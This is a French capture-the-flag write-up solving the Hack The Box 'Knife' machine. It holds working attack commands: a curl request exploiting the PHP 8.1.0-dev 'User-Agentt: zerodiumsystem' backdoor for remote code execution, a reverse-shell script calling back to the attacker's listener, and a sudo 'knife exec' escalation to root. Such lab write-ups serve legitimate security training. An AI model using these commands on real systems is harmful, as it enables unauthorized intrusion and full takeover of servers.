---
title: "Hack The Box — Knife : Writeup"
date: 2026-12-24 00:00:00 +0100
categories: [Box, HackTheBox]
tags: [linux, php, php-backdoor, rce, curl, whatweb, reverse-shell, sudo, knife, gtfobins, privilege-escalation, HackTheBox]
description: "Résolution de la machine Knife sur Hack The Box : exploitation d'une backdoor présente dans PHP 8.1.0-dev, puis élévation de privilèges via le binaire knife."
image:
  path: /assets/img/htb/knife/knife-banner.png
  alt: Knife Banner
---

# Hack The Box — Knife

## Informations sur la machine

* **Cible** : `10.129.x.x`
* **Système d'exploitation** : Linux
* **Difficulté** : Easy

---

## 1. Reconnaissance avec Nmap

Je commence l'exploitation par un scan des ports avec Nmap afin d'identifier les services accessibles sur la machine.

**Résultat :**

![nmap resultat](/assets/img/htb/knife/nmap-result.png)

Les résultats du scan révèlent que deux ports sont ouverts :

| Port | Service |
| ---- | ------- |
| 22   | SSH     |
| 80   | HTTP    |

---

## 2. Énumération du serveur web

La page `http://10.129.x.x` révèle une page web sans réel intérêt.

![page web](/assets/img/htb/knife/web.png)

Lorsqu'on lance un `curl` avec l'option `-I`, on découvre dans les en-têtes de réponse une information plutôt intéressante : le serveur utilise PHP **8.1.0-dev**.

![curl headers](/assets/img/htb/knife/curl.png)

On pouvait également utiliser WhatWeb pour obtenir cette information.

![whatweb](/assets/img/htb/knife/whatweb.png)

En effectuant quelques recherches sur cette version de PHP, on découvre qu'elle renferme une backdoor permettant d'exécuter des commandes système arbitraires via un en-tête HTTP particulier : `User-Agentt`.

Cet article explique cette vulnérabilité :

[Remote Code Execution in PHP 8.1.0-dev via HTTP Header Injection](https://cybertamarin.medium.com/remote-code-execution-in-php-8-1-0-dev-via-http-header-injection-cyber-tamarin-f151f741f724)

Pour exploiter cette backdoor, il suffit d'ajouter un en-tête personnalisé à la requête HTTP. Par exemple :

`User-Agentt: zerodiumsystem('id');`

Afin de tester cette vulnérabilité, je lance la commande suivante :

```bash
curl -i http://10.129.x.x -H "User-Agentt: zerodiumsystem('id');"
```

![curl exploit](/assets/img/htb/knife/curl-exploit.png)

Et on voit bien que le serveur nous renvoie les informations relatives à l'utilisateur sous lequel le serveur s'exécute. L'exécution de commandes à distance fonctionne donc correctement.

---

## 3. Exploitation et obtention d'un shell

Je trouve alors un dépôt GitHub qui propose un PoC ainsi qu'un script permettant d'obtenir un reverse shell en exploitant cette backdoor.

J'ouvre un listener sur le port 4444 avec Netcat :

```bash
nc -lvnp 4444
```

Puis je lance le script Python en lui fournissant l'adresse IP de la cible, mon adresse IP et le port d'écoute :

```bash
python3 revshell_php_8.1.0-dev.py http://10.129.x.x 10.10.x.x 4444
```

Et voilà ! Je suis désormais connecté à la machine en tant que `james`.

![reverse shell](/assets/img/htb/knife/revshell.png)

Je stabilise ensuite mon shell en suivant les étapes suivantes :

1. Sur la cible, je spawn un bash interactif :
   `python3 -c 'import pty; pty.spawn("/bin/bash")'`
2. J'exporte le type de terminal :
   `export TERM=xterm-256color`
3. Je mets le processus en arrière-plan avec `Ctrl + Z`.
4. Côté attaquant, je désactive l'écho local et repasse le processus au premier plan :
   `stty raw -echo; fg`

En me déplaçant dans le répertoire de l'utilisateur `james`, je trouve le premier flag.

**Flag user :**

```text
33**************************21ea
```

---

## 4. Élévation de privilèges avec Knife

Maintenant que j'ai accès à la machine, je lance un `sudo -l` afin de vérifier les commandes que l'utilisateur `james` est autorisé à exécuter avec des privilèges élevés.

![sudo -l](/assets/img/htb/knife/sudo-l.png)

Une ligne attire particulièrement mon attention :

```text
(root) NOPASSWD: /usr/bin/knife
```

Cela signifie que l'utilisateur `james` est autorisé à exécuter le binaire `knife` avec les privilèges de root, sans avoir besoin de fournir de mot de passe.

En effectuant quelques recherches, je tombe sur GTFOBins, qui référence justement une méthode permettant d'exploiter ce binaire :

[GTFOBins — Knife](https://gtfobins.org/gtfobins/knife/#inherit)

![gtfobins knife](/assets/img/htb/knife/gtfobins.png)

La commande proposée permet d'exécuter des commandes système avec les privilèges du processus qui lance `knife`.

Je l'utilise donc pour obtenir un shell root :

```bash
sudo knife exec -E 'exec "/bin/sh"'
```

![root shell](/assets/img/htb/knife/root-shell.png)

Et voilà, nous sommes maintenant connectés en tant que `root` !

Je me déplace dans le répertoire de root et je récupère le dernier flag.

**Flag root :**

```text
8d**************************4a27
```

---

La compromission complète de la machine est désormais terminée.

Une machine plutôt sympa, avec une première exploitation assez intéressante autour d'une version vulnérable de PHP et une élévation de privilèges qui se résume finalement à une simple commande sudo.

GG !
